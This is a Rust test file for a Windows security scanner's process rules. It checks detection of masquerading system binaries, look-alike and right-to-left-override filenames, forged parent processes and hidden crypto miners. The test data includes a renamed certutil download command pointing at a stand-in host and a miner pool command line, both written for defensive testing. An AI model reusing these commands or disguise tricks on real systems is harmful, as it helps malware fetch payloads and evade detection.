//! Tests for the process rules, with harmless and suspicious examples. Nothing here is ever run.

use super::*;
use crate::allow::{AllowError, AllowList};
use crate::model::Severity;
use crate::paths::SystemPaths;
use crate::raw::FileFacts;
use std::sync::Arc;

type File = Option<Arc<FileFacts>>;

fn facts(sig: SigState, signer: &str, original: &str) -> File {
    Some(Arc::new(FileFacts {
        sig,
        signer: (!signer.is_empty()).then(|| signer.into()),
        microsoft_root: signer.starts_with("Microsoft"),
        original_filename: (!original.is_empty()).then(|| original.into()),
        sha256: Some("ab".repeat(32)),
        beside_winring0: false,
        replaceable: None,
    }))
}

fn ms(original: &str) -> File {
    facts(SigState::Valid, "Microsoft Windows", original)
}

fn unsigned() -> File {
    facts(SigState::Unsigned, "", "")
}

fn proc(pid: u32, ppid: u32, path: &str, cmd: &str, file: File) -> RawProcess {
    RawProcess {
        pid,
        ppid,
        created: 1000 + i64::from(pid),
        name: paths::file_name(path).into(),
        path: Some(path.into()),
        cmdline: Some(cmd.into()),
        file,
        on_disk: Some(true),
        ..Default::default()
    }
}

fn eval_with(procs: &[RawProcess], allow: &AllowList) -> (Vec<Finding>, Suppressed) {
    let sys = SystemPaths::default();
    let mut sup = Suppressed::default();
    let f = evaluate(procs, &Context { sys: &sys, allow, now: "t" }, &mut sup);
    (f, sup)
}

fn eval(procs: &[RawProcess]) -> Vec<Finding> {
    eval_with(procs, &AllowList::default()).0
}

fn fired(f: &[Finding], rule: &str) -> bool {
    f.iter().any(|f| f.signals.iter().any(|s| s.rule == rule))
}

#[test]
fn normal_system_tree_is_quiet() {
    let f = eval(&[
        proc(10, 4, r"C:\Windows\System32\services.exe", "", ms("services.exe")),
        proc(20, 10, r"C:\Windows\System32\svchost.exe", "svchost.exe -k netsvcs", ms("svchost.exe.mui")),
        proc(30, 20, r"C:\Windows\explorer.exe", "explorer.exe", ms("EXPLORER.EXE.MUI")),
        proc(40, 30, r"C:\Windows\System32\cmd.exe", "cmd.exe", ms("Cmd.Exe.MUI")),
    ]);
    assert!(f.is_empty(), "{f:?}");
}

#[test]
fn developer_tools_are_quiet() {
    let node = facts(SigState::Valid, "OpenJS Foundation", "node.exe");
    let docker = facts(SigState::Valid, "Docker Inc", "");
    let f = eval(&[
        proc(10, 4, r"C:\Program Files\nodejs\node.exe", "node server.js", node),
        proc(20, 10, r"C:\Users\me\dev\app\node_modules\esbuild\esbuild.exe", "esbuild --service", unsigned()),
        proc(30, 10, r"C:\Users\me\AppData\Local\Programs\tool\tool.exe", "tool", unsigned()),
        proc(40, 10, r"C:\Program Files\Docker\Docker\com.docker.backend.exe", "", docker),
    ]);
    assert!(f.is_empty(), "{f:?}");
}

#[test]
fn system_name_in_wrong_folder() {
    // Even a genuine Microsoft-signed file counts: attackers copy real tools.
    let f = eval(&[proc(10, 4, r"C:\Users\me\AppData\Roaming\svchost.exe", "", ms("svchost.exe"))]);
    assert!(fired(&f, "PROC-MASQ-PATH"));
    assert!(f[0].severity >= Severity::High);
    // Inside the Windows folder, but not where it belongs.
    assert!(fired(&eval(&[proc(1, 4, r"C:\Windows\svchost.exe", "", None)]), "PROC-MASQ-PATH"));
}

#[test]
fn look_alike_names() {
    for n in ["svch0st.exe", "scvhost.exe", "svchosts.exe", "lsas.exe", "expl0rer.exe"] {
        let f = eval(&[proc(10, 4, &format!(r"C:\dev\{n}"), "", unsigned())]);
        assert!(fired(&f, "PROC-MASQ-NAME"), "{n}");
    }
    let signed = facts(SigState::Valid, "Acme", "");
    assert!(eval(&[proc(10, 4, r"C:\dev\service.exe", "", signed)]).is_empty());
}

#[test]
fn misleading_text() {
    for p in ["C:\\dev\\invoice.pdf.exe", "C:\\dev\\inv\u{202E}fdp.exe", r"C:\Windows \System32\tool.exe"] {
        assert!(fired(&eval(&[proc(10, 4, p, "", None)]), "PROC-MASQ-TEXT"), "{p}");
    }
}

#[test]
fn renamed_tool_is_seen_and_its_command_analysed() {
    let cmd = "update.exe -urlcache -f http://example.invalid/a a";
    let f = eval(&[proc(10, 4, r"C:\dev\update.exe", cmd, ms("CertUtil.exe.mui"))]);
    assert!(fired(&f, "PROC-RENAMED") && fired(&f, "CMD-LOLBIN"));
    assert_eq!(f[0].severity, Severity::Critical);
}

#[test]
fn office_starting_powershell() {
    let word_file = facts(SigState::Valid, "Microsoft Corporation", "WinWord.exe");
    let word = proc(10, 4, r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE", "", word_file);
    let ps = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe";
    let child = proc(20, 10, ps, "powershell -c Get-Date", ms("PowerShell.EXE.MUI"));
    assert!(fired(&eval(&[word.clone(), child.clone()]), "PROC-PARENT-DOC"));

    // Same PIDs, but the "parent" is younger: its PID was reused, so it is not the parent.
    let reused = RawProcess { created: 5000, ..word };
    assert!(eval(&[reused, child]).is_empty());
}

#[test]
fn browser_helper_apps_are_quiet() {
    let chrome_file = facts(SigState::Valid, "Google LLC", "");
    let chrome = proc(10, 4, r"C:\Program Files\Google\Chrome\Application\chrome.exe", "", chrome_file);
    let cmd_exe = r"C:\Windows\System32\cmd.exe";
    let host = r#"cmd.exe /d /s /c ""C:\x\host.bat" chrome-extension://abc/ < \\.\pipe\chrome.nativeMessaging.in.1""#;
    let f = eval(&[chrome.clone(), proc(20, 10, cmd_exe, host, None)]);
    assert!(f.is_empty(), "{f:?}");
    assert!(fired(&eval(&[chrome, proc(20, 10, cmd_exe, "cmd /c calc", None)]), "PROC-PARENT-DOC"));
}

#[test]
fn svchost_with_wrong_parent() {
    let f = eval(&[
        proc(10, 4, r"C:\Windows\explorer.exe", "", ms("")),
        proc(20, 10, r"C:\Windows\System32\svchost.exe", "", ms("")),
    ]);
    assert!(fired(&f, "PROC-PARENT-SYS"));
}

#[test]
fn remaining_process_rules() {
    let mut p = proc(10, 4, r"C:\Users\me\AppData\Local\Temp\x.exe", "", unsigned());
    assert_eq!(eval(std::slice::from_ref(&p))[0].severity, Severity::Low);
    p.integrity = Some(Integrity::High);
    p.on_disk = Some(false);
    p.cpu_percent = 60.0;
    let f = eval(&[p]);
    for r in ["PROC-PRIV-PATH", "PROC-NOIMAGE", "PROC-CPU", "SIG-UNSIGNED", "LOC-WRITABLE"] {
        assert!(fired(&f, r), "{r}");
    }
    let with = |s| eval(&[proc(1, 4, r"C:\dev\a.exe", "", facts(s, "", ""))]);
    assert!(fired(&with(SigState::HashMismatch), "SIG-MISMATCH"));
    assert!(fired(&with(SigState::Untrusted), "SIG-UNTRUSTED"));
}

#[test]
fn allowlist_hides_identity_but_never_behaviour() -> Result<(), AllowError> {
    let hash = "ab".repeat(32);
    let json = format!(r#"[{{"path":"C:\\Users\\me\\AppData\\Local\\Temp\\x.exe","sha256":"{hash}"}}]"#);
    let allow = AllowList::parse(&json)?;
    let mut p = proc(10, 4, r"C:\Users\me\AppData\Local\Temp\x.exe", "x", unsigned());
    let (f, sup) = eval_with(std::slice::from_ref(&p), &allow);
    assert!(f.is_empty());
    assert_eq!(sup.allowlisted_signals, 2);
    p.cmdline = Some("x -o stratum+tcp://pool.example.invalid:1".into());
    assert!(fired(&eval_with(&[p], &allow).0, "CMD-MINER"));
    Ok(())
}

#[test]
fn copies_are_merged() {
    let mk = |pid| proc(pid, 4, r"C:\Users\Public\x.exe", "x", unsigned());
    let f = eval(&[mk(10), mk(11), mk(12)]);
    assert_eq!(f.len(), 1);
    assert_eq!(f[0].pids, [10, 11, 12]);
}

#[test]
fn records_do_not_leak_secrets() -> Result<(), serde_json::Error> {
    let json = serde_json::to_string(&records(&[proc(10, 4, r"C:\dev\a.exe", "a --password hunter2", None)]))?;
    assert!(json.contains("REDACTED") && !json.contains("hunter2"));
    Ok(())
}

#[test]
fn disguised_miner_is_critical() {
    // Modelled on a real case: an unsigned miner posing as dllhost, started by a hidden task.
    let mut facts =
        FileFacts { sig: SigState::Unsigned, original_filename: Some("dllhost.exe".into()), ..Default::default() };
    facts.beside_winring0 = true;
    let mut p = proc(10, 4, r"C:\Users\me\AppData\Roaming\DLL\dlIhost.exe", "", Some(Arc::new(facts)));
    (p.cmdline, p.denied, p.cpu_percent) = (None, true, 32.0);
    let f = eval(&[p]);
    for r in ["PROC-MASQ-NAME", "PROC-FAKE-SYS", "PROC-MINER-KIT", "PROC-PRIV-PATH", "PROC-CPU"] {
        assert!(fired(&f, r), "{r}");
    }
    assert_eq!(f[0].severity, Severity::Critical);
}

#[test]
fn look_alike_letters() {
    for n in ["dlIhost.exe", "Isass.exe", "svch0st.exe", "exp1orer.exe", "\u{441}srss.exe"] {
        let f = eval(&[proc(10, 4, &format!(r"C:\dev\{n}"), "", None)]);
        assert!(f.iter().any(|f| f.score >= 75), "{n}");
    }
    // Real names in capitals are not imitations.
    assert!(eval(&[proc(10, 4, r"C:\Windows\System32\SIHOST.EXE", "", ms("sihost.exe"))]).is_empty());
}

fn with_starters(procs: &[RawProcess]) -> Vec<RawProcess> {
    let found = starters(procs, procs);
    let with = |p: &RawProcess| RawProcess { starter: found.get(&(p.pid, p.created)).cloned(), ..p.clone() };
    procs.iter().map(with).collect()
}

#[test]
fn a_program_may_replace_its_own_copy() {
    let shell = r"C:\Program Files\Git\usr\bin\bash.exe";
    let tool = RawProcess { creator: Some(21), ..proc(30, 20, r"C:\Program Files\Git\usr\bin\env.exe", "env", ms("")) };
    let run = |starter: &str| {
        eval(&with_starters(&[proc(20, 4, shell, "a", ms("")), proc(21, 20, starter, "b", ms("")), tool.clone()]))
    };
    assert!(!fired(&run(shell), "PROC-PARENT-FAKE"));
    assert!(fired(&run(r"C:\Users\me\bash.exe"), "PROC-PARENT-FAKE"), "the same name is not the same program");
}

#[test]
fn a_reused_id_does_not_hide_the_starter() {
    let mut later = proc(12, 4, r"C:\Windows\System32\svchost.exe", "svchost", ms("svchost.exe"));
    later.created = 5000;
    let mut child = proc(30, 20, r"C:\Program Files\App\child.exe", "child", ms(""));
    child.creator = Some(12);
    let tool = proc(12, 4, r"C:\Users\me\tool.exe", "tool", ms(""));
    let all = with_starters(&[tool, proc(20, 4, r"C:\Windows\explorer.exe", "e", ms("")), child, later]);
    assert!(all[2].starter.as_ref().is_some_and(|s| s.name == "tool.exe"));
    let f = eval(&all);
    assert!(f.iter().any(|f| f.score >= 50 && f.signals.iter().any(|s| s.rule == "PROC-PARENT-FAKE")));
    // The starter stays known after it has ended.
    assert!(fired(&eval(&all[2..3]), "PROC-PARENT-FAKE"));
}

#[test]
fn a_forged_parent_is_seen() {
    let run = |creator: u32| {
        let mut child = proc(30, 20, r"C:\Program Files\App\child.exe", "child", ms(""));
        child.creator = Some(creator);
        eval(&with_starters(&[
            proc(10, 4, r"C:\Windows\System32\svchost.exe", "svchost", ms("svchost.exe")),
            proc(11, 4, r"C:\Windows\System32\rundll32.exe", "rundll32", ms("rundll32.exe")),
            proc(12, 4, r"C:\Users\me\tool.exe", "tool", ms("")),
            proc(20, 4, r"C:\Windows\explorer.exe", "explorer", ms("explorer.exe")),
            child,
        ]))
    };
    assert!(!fired(&run(20), "PROC-PARENT-FAKE"), "the parent started it");
    assert!(!fired(&run(4), "PROC-PARENT-FAKE"), "the kernel started it");
    assert!(!fired(&run(10), "PROC-PARENT-FAKE"), "Windows does this for admin prompts");
    for creator in [11, 12, 99] {
        assert!(fired(&run(creator), "PROC-PARENT-FAKE"), "{creator}");
    }
}
